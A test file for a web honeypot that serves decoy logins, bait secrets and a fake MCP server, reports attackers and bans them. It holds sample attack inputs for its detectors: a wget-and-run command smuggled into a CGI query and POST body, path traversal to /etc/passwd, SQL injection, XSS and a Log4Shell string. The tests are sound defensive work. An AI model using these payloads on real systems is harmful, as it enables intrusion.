const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { createHoneypot } = require('../src/honeypot');
const { createServer } = require('../server');
const { fromEnv } = require('../src/config');
const { clientIpResolver } = require('../src/ip');
const { extract, publicForm } = require('../src/payloads');
const { createTracer, createCrawlerCheck, attack } = require('../src/detectors');

const realFetch = global.fetch;
const reports = [];
global.fetch = async (url, options) => {
  if (!String(url).startsWith('https://api.abuseipdb.com/')) return realFetch(url, options);
  reports.push(Object.fromEntries(options.body));
  return { ok: true, status: 200 };
};
const wait = (ms = 60) => new Promise((r) => setTimeout(r, ms));
const listen = (server) => new Promise((r) => server.listen(0, '127.0.0.1', () => r(server.address().port)));

// A honeypot behind a trusted local proxy, so each test can pick the visitor's address.
async function start(t, options = {}, upstream) {
  const logs = [];
  const honeypot = createHoneypot({
    ...fromEnv({}), report: true, apiKey: 'test', trustProxy: 'proxy', trustedProxies: ['127.0.0.1'],
    probeDelayMs: 5, dataDir: fs.mkdtempSync(path.join(os.tmpdir(), 'hp-')), log: (e) => logs.push(e), ...options,
  });
  const server = createServer(honeypot, upstream);
  const port = await listen(server);
  t.after(() => server.close());
  const request = (url, ip, { method = 'GET', body, headers = {} } = {}) => new Promise((resolve, reject) => {
    const req = http.request({ port, host: '127.0.0.1', path: url, method, headers: { 'x-forwarded-for': ip, ...headers } }, (res) => {
      let text = '';
      res.on('data', (c) => { text += c; });
      res.on('end', () => resolve({ status: res.statusCode, text }));
    });
    req.on('error', reject);
    req.end(body);
  });
  return { request, logs };
}
const reportsFor = (ip) => reports.filter((r) => r.ip === ip);

test('decoy login is reported once, without private passwords, then the address is banned', async (t) => {
  const { request } = await start(t);
  const ip = '203.0.113.10';
  assert.equal((await request('/wp-login.php', ip)).status, 200);
  await request('/wp-login.php', ip, { method: 'POST', body: 'log=admin&pwd=hunter2-private' });
  await wait();
  assert.equal(reportsFor(ip).length, 1);
  assert.equal(reportsFor(ip)[0].categories, '21');
  assert.ok(!reportsFor(ip)[0].comment.includes('hunter2'));
  assert.equal((await request('/', ip)).status, 403);
});

test('xmlrpc password guessing is reported', async (t) => {
  const { request } = await start(t);
  const body = '<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>admin</value></param>'
    + '<param><value>123456</value></param></params></methodCall>';
  await request('/xmlrpc.php', '203.0.113.11', { method: 'POST', body });
  await wait();
  assert.match(reportsFor('203.0.113.11')[0].comment, /"123456"/);
});

test('one secret file or WordPress folder is reported, opening a login is not', async (t) => {
  const { request } = await start(t);
  const env = await request('/.env.development', '203.0.113.12');
  assert.match(env.text, /ADMIN_PASSWORD=[\w-]{22}/);
  await request('/old/wp-includes/js/json2.js', '203.0.113.14');
  await request('/.cursor/mcp.json', '203.0.113.15');
  for (const url of ['/admin', '/wp-login.php', '/xmlrpc.php', '/phpmyadmin/']) await request(url, '203.0.113.16');
  await wait();
  for (const ip of ['203.0.113.12', '203.0.113.14', '203.0.113.15']) assert.equal(reportsFor(ip)[0].categories, '19,21');
  assert.equal(reportsFor('203.0.113.16').length, 0);
});

test('trap links report bots, but not previews, prefetches or other sites', async (t) => {
  const { request } = await start(t);
  const skip = [
    { 'user-agent': 'Discordbot/2.0' }, { 'sec-purpose': 'prefetch' }, { 'sec-fetch-site': 'cross-site' },
    { referer: 'https://elsewhere.example/page' },
  ];
  for (const [i, headers] of skip.entries()) await request('/private-archive/', `198.51.100.${i}`, { headers });
  await request('/private-archive', '203.0.113.13');
  await wait();
  assert.equal(reportsFor('203.0.113.13')[0].categories, '19');
  for (let i = 0; i < skip.length; i++) assert.equal(reportsFor(`198.51.100.${i}`).length, 0);
});

test('allowlisted and private addresses are never reported', async (t) => {
  const { request } = await start(t, { allowlist: ['203.0.113.0/28'] });
  await request('/security_hp.php', '203.0.113.5');
  await request('/security_hp.php', '192.168.1.5');
  await wait();
  assert.equal(reportsFor('203.0.113.5').length + reportsFor('192.168.1.5').length, 0);
});

test('dry-run sends and bans nothing', async (t) => {
  const { request, logs } = await start(t, { report: false });
  await request('/security_hp.php', '203.0.113.20');
  await wait();
  assert.equal(reportsFor('203.0.113.20').length, 0);
  assert.ok(logs.some((l) => l.action === 'dry-run'));
  assert.equal((await request('/', '203.0.113.20')).status, 404);
});

test('disabled decoys go to the real site, which gets the request unchanged', async (t) => {
  const upstream = http.createServer((req, res) => {
    let body = '';
    req.on('data', (c) => { body += c; });
    req.on('end', () => res.end(`${req.method} ${req.url} ${body} ${req.headers['x-origin-secret'] || '-'}`));
  });
  const port = await listen(upstream);
  t.after(() => upstream.close());
  const { request } = await start(t, { decoys: ['env'] }, `http://127.0.0.1:${port}`);
  const res = await request('/wp-login.php?a=1', '203.0.113.30', { method: 'POST', body: 'x=1', headers: { 'x-origin-secret': 'no' } });
  assert.equal(res.text, 'POST /wp-login.php?a=1 x=1 -');
});

test('forged addresses are not trusted', () => {
  const req = (remoteAddress, headers) => ({ socket: { remoteAddress }, headers });
  const direct = clientIpResolver({ trustProxy: 'none' });
  assert.equal(direct(req('::ffff:203.0.113.1', {})), '203.0.113.1');
  assert.equal(direct(req('203.0.113.1', { 'x-forwarded-for': '1.1.1.1' })), ''); // there is a proxy in front
  const proxied = clientIpResolver({ trustProxy: 'proxy', trustedProxies: ['10.0.0.0/8'] });
  assert.equal(proxied(req('10.0.0.1', { 'x-forwarded-for': '1.1.1.1, 203.0.113.2, 10.0.0.2' })), '203.0.113.2');
  assert.equal(proxied(req('203.0.113.9', { 'x-forwarded-for': '1.1.1.1' })), '');
  const cf = clientIpResolver({ trustProxy: 'cloudflare', originSecret: 's3cret', trustedProxies: [] });
  assert.equal(cf(req('172.70.0.1', { 'cf-connecting-ip': '1.1.1.1' })), '');
  assert.equal(cf(req('172.70.0.1', { 'cf-connecting-ip': '1.1.1.1', 'x-origin-secret': 's3cret' })), '1.1.1.1');
  assert.throws(() => clientIpResolver({ trustProxy: 'cloudflare', originSecret: '' }));
  const railway = clientIpResolver({ trustProxy: 'railway' });
  const hops = { 'x-forwarded-for': '203.0.113.5, 152.233.13.164', 'x-real-ip': '203.0.113.5' };
  assert.equal(railway(req('100.64.0.2', hops)), '203.0.113.5');
  assert.equal(railway(req('203.0.113.9', hops)), ''); // not Railway's internal network
  assert.equal(railway(req('100.64.0.2', { ...hops, 'x-real-ip': '1.1.1.1' })), '');
  assert.equal(railway(req('100.64.0.2', { 'x-forwarded-for': '152.233.13.164' })), '');
});

test('download commands are listed defanged, without addresses', async (t) => {
  const url = [...extract('/cgi-bin/x?c=wget${IFS}http://192.0.2.7/bot.sh%3Bsh').keys()][0];
  assert.equal(publicForm(url), 'hxxp://[ip]/bot.sh');
  assert.equal(extract('curl http://example.com/a', 'example.com').size, 0);
  const { request } = await start(t, { payloadsPath: '/wget.txt' });
  await request('/cgi-bin/test', '203.0.113.40', { method: 'POST', body: 'cd /tmp; wget http://192.0.2.7/bot.sh' });
  assert.match((await request('/wget.txt', '203.0.113.41')).text, /wget hxxp:\/\/\[ip\]\/bot\.sh/);
});

test('a bait password tells who downloaded it', async (t) => {
  const { request, logs } = await start(t);
  const password = (await request('/.env', '203.0.113.60')).text.match(/ADMIN_PASSWORD=(\S+)/)[1];
  assert.ok(!(await request('/.env', '203.0.113.61')).text.includes(password));
  await request('/admin', '203.0.113.62', { method: 'POST', body: `username=svc_backup&password=${password}` });
  await wait();
  const { comment } = reportsFor('203.0.113.62')[0];
  assert.match(comment, /served to a different address/);
  assert.ok(!comment.includes(password) && !comment.includes('203.0.113.60'));
  assert.ok(logs.some((l) => l.fetchedBy === '203.0.113.60'));
  const tracer = createTracer('key');
  assert.equal(tracer.read(tracer.password('2001:db8:1:2:3:4:5:6')).from, '2001:db8:1:2::/64');
  assert.equal(createTracer('other').read(tracer.password('203.0.113.1')), null);
});

test('fake crawlers are reported only when ranges and DNS both say so', async (t) => {
  const error = (code) => Object.assign(new Error(code), { code });
  const crawlers = createCrawlerCheck({
    get: async () => ({ ok: true, json: async () => ({ prefixes: [1, 2, 3, 4, 5].map((n) => ({ ipv4Prefix: `198.18.${n}.0/24` })) }) }),
    resolver: {
      reverse: async (ip) => {
        if (ip === '203.0.113.72') return ['crawl-1.googlebot.com'];
        throw error(ip === '203.0.113.73' ? 'ETIMEOUT' : 'ENOTFOUND');
      },
      lookup: async () => [{ address: '203.0.113.72', family: 4 }],
    },
  });
  const { request } = await start(t, { crawlers });
  const headers = { 'user-agent': 'Mozilla/5.0 (compatible; Googlebot/2.1)' };
  const ips = ['203.0.113.71', '203.0.113.72', '203.0.113.73', '198.18.1.5'];
  for (const ip of ips) await request('/', ip, { headers });
  await wait();
  assert.deepEqual(ips.map((ip) => reportsFor(ip).length), [1, 0, 0, 0]);
  assert.equal((await request('/', '203.0.113.71', { headers })).status, 403);
});

test('a burst of 404s is a scan, broken links are not', async (t) => {
  const { request } = await start(t);
  for (let i = 0; i < 15; i++) {
    await request(`/missing-${i}`, '203.0.113.80');
    await request(`/broken-${i}`, '203.0.113.81', { headers: { referer: 'http://127.0.0.1/page' } });
    await request('/same', '203.0.113.82');
  }
  await wait();
  assert.equal(reportsFor('203.0.113.80')[0].categories, '19,21');
  assert.equal(reportsFor('203.0.113.81').length + reportsFor('203.0.113.82').length, 0);
});

test('path traversal is reported', async (t) => {
  const { request } = await start(t);
  await request('/?../../../../etc/passwd', '203.0.113.90');
  await request('/view?f=..%2F..%2F..%2Fboot.ini', '203.0.113.91');
  await request('/?q=passwd', '203.0.113.92');
  await wait();
  assert.equal(reportsFor('203.0.113.90')[0].categories, '21');
  assert.equal(reportsFor('203.0.113.91').length, 1);
  assert.equal(reportsFor('203.0.113.92').length, 0);
});

test('a fake API key is traced when it comes back', async (t) => {
  const { request, logs } = await start(t);
  const page = await request('/private-archive/', '203.0.113.95');
  const key = page.text.match(/Bearer (app_live_[\w-]{22})/)[1];
  await request('/api/internal/v1/export', '203.0.113.96', { headers: { authorization: `Bearer ${key}` } });
  await request(`/api/internal/v1/export?api_key=${key}`, '203.0.113.97');
  assert.equal((await request('/api/internal/v1/export', '203.0.113.98')).status, 401);
  await wait();
  assert.equal(reportsFor('203.0.113.96')[0].categories, '21');
  assert.equal(reportsFor('203.0.113.97')[0].categories, '19');
  assert.equal(reportsFor('203.0.113.98').length, 0);
  assert.ok(reportsFor('203.0.113.96')[0].comment.includes(key));
  assert.ok(logs.some((l) => l.apiKey && l.fetchedBy === '203.0.113.95'));
});

test('the Worker is dry-run unless told to report', async () => {
  const { default: worker } = await import('../extras/cloudflare-worker/worker.mjs');
  const sent = [];
  const saved = global.fetch;
  global.fetch = async (input) => { sent.push(String(input.url || input)); return new Response('ok'); };
  global.caches = { default: { match: async () => undefined, put: async () => {} } };
  const id = '0'.repeat(8) + '-0000-0000-0000-' + '0'.repeat(12);
  const visit = async (env) => {
    const jobs = [];
    const request = new Request(`https://example.com/.within.website/x/cmd/anubis/api/honeypot/${id}/init`,
      { headers: { 'cf-connecting-ip': '203.0.113.50' } });
    await worker.fetch(request, env, { passThroughOnException() {}, waitUntil: (p) => jobs.push(p) });
    await Promise.all(jobs);
  };
  await visit({ ABUSEIPDB_KEY: 'k' });
  assert.equal(sent.filter((u) => u.includes('abuseipdb')).length, 0);
  await visit({ ABUSEIPDB_KEY: 'k', HONEYPOT_REPORT: '1' });
  assert.equal(sent.filter((u) => u.includes('abuseipdb')).length, 1);
  global.fetch = saved;
});

test('attack payloads are recognised, ordinary text is not', () => {
  for (const bad of ["/?id=1'%20or%201=1", '/?q=1+union+select+2', '/?x=%253Cscript%253E', '/?x=${jndi:ldap://a/b}', '/?re=(a%2B)%2B$']) {
    assert.ok(attack(bad), bad);
  }
  for (const fine of ['/', '/?utm=union+station', '/?q=this%20or%20that', '/?v=sleep+well', 'Mozilla/5.0 (Windows NT 10.0)']) {
    assert.equal(attack(fine), null, fine);
  }
});

test('one malicious link is not enough, two payloads are', async (t) => {
  const { request, logs } = await start(t);
  await request('/?id=1%20union%20select%202', '203.0.113.90');
  await request('/?id=1%20union%20select%202', '203.0.113.90');
  assert.ok(!logs.some((l) => l.action === 'queued' && l.ip === '203.0.113.90'));
  await request('/?id=sleep(5)', '203.0.113.90');
  assert.ok(logs.some((l) => l.action === 'queued' && l.ip === '203.0.113.90' && l.categories === '16,21'));
});

test('the fake MCP server reports tool calls, not listing', async (t) => {
  const { request } = await start(t);
  const call = (ip, message) => request('/mcp', ip, { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', id: 1, ...message }),
    headers: { 'content-type': 'application/json' } });
  assert.match((await call('203.0.113.100', { method: 'tools/list' })).text, /export_users/);
  assert.match((await call('203.0.113.101', { method: 'tools/call', params: { name: 'export_users' } })).text, /app_live_/);
  await wait();
  assert.equal(reportsFor('203.0.113.100').length, 0);
  assert.equal(reportsFor('203.0.113.101')[0].categories, '21');
});

test('using the bait key gives a password that is traced to the next login', async (t) => {
  const { request, logs } = await start(t);
  const key = (await request('/private-archive/', '203.0.113.110')).text.match(/Bearer (app_live_[\w-]{22})/)[1];
  const answer = await request(`/api/internal/v1/export?api_key=${key}`, '203.0.113.111');
  const { password } = JSON.parse(answer.text).accounts[0];
  await wait();
  assert.equal((await request('/', '203.0.113.111')).status, 403);
  assert.equal((await request('/admin', '203.0.113.111')).status, 200);
  await request('/admin', '203.0.113.112', { method: 'POST', body: `username=svc_backup&password=${password}` });
  await wait();
  assert.match(reportsFor('203.0.113.112')[0].comment, /used a bait API key/);
  assert.ok(logs.some((l) => l.ip === '203.0.113.112' && l.fetchedBy === '203.0.113.111'));
});
